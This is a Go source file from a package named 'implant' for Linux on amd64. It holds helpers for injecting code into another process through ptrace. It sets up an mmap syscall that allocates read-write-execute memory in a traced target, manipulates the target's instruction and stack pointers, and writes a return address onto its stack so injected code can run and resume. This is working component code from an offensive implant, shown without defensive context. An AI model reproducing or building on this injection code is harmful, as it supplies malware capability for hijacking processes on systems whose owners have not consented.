//go:build linux && amd64
// +build linux,amd64

package implant

import (
	"encoding/binary"
	"fmt"
	"syscall"
)

func setMmapRegsArch(regs *syscall.PtraceRegs, size uint64) {
	regs.Rax = 9
	regs.Rdi = 0
	regs.Rsi = size
	regs.Rdx = 7
	regs.R10 = 0x22
	regs.R8 = ^uint64(0)
	regs.R9 = 0
}

func getRetRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rax
}

func getPCRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rip
}

func setPCRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Rip = val
}

func getSPRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rsp
}

func setSPRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Rsp = val
}



func prepareReturnArch(pid int, regs *syscall.PtraceRegs, origPC uint64) error {
	newSP := (regs.Rsp - 8) &^ 0xF
	var ret [8]byte
	binary.LittleEndian.PutUint64(ret[:], origPC)
	if _, err := syscall.PtracePokeData(pid, uintptr(newSP), ret[:]); err != nil {
		return fmt.Errorf("push return address: %w", err)
	}
	regs.Rsp = newSP
	return nil
}
